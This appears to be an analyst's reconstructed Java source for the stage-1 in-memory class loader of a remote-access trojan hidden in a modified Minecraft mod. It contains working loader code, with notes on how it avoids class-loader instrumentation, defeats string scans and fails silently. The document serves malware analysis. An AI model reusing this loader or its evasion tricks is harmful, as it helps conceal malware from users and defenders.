/*
 * Jevil RAT (JVR2) — RECONSTRUCTED SOURCE
 * ========================================
 *
 * Stage 1 reflective class loader — MODIFICATION 2 of 3: this entire class is
 * malicious; it does not exist in the stock Clumps mod. It is the bridge
 * between the decryptor in MixinExperienceOrb and the stage-2 payload.
 *
 * Reconstruction rules: identifiers (preload) are the operator's own names
 * recovered from the class file; comments are analyst-written. Bytecode of
 * the original class is preserved in the sample itself; the full CFR output
 * of the trojanized JAR is in workbench/decompiled/.
 */
package com.blamejared.clumps.mixin;

import java.lang.invoke.MethodHandle;
import java.lang.invoke.MethodHandles;
import java.lang.invoke.MethodType;

/**
 * Defines the decrypted stage-2 class in memory and force-initializes it.
 *
 * Technique notes:
 *  - Uses {@code MethodHandles.Lookup.defineClass} instead of the classic
 *    {@code ClassLoader.defineClass} — no custom ClassLoader object is ever
 *    created, which is stealthier against agents that instrument class loaders.
 *  - The method name is assembled as "define" + "Class" at runtime to defeat
 *    naive constant-pool string scans for "defineClass".
 *  - {@code ensureInitialized} runs the class's static initializer, which is
 *    what actually starts the payload (daemon thread "clumps-cache").
 *  - Every throwable is swallowed: a failed load must never break the game.
 */
final class MixinExperienceOrbAssets {

    private MixinExperienceOrbAssets() {
    }

    static void preload(byte[] stage2Class) {
        try {
            MethodHandles.Lookup lookup = MethodHandles.lookup();
            MethodType defineSignature = MethodType.methodType(Class.class, byte[].class);
            MethodHandle defineClass = lookup.findVirtual(MethodHandles.Lookup.class,
                    "define".concat("Class"), defineSignature);
            Class<?> loaded = (Class<?>) defineClass.invoke(lookup, stage2Class);
            lookup.ensureInitialized(loaded);
        } catch (Throwable ignored) {
            // silent: never break the host mod
        }
    }
}
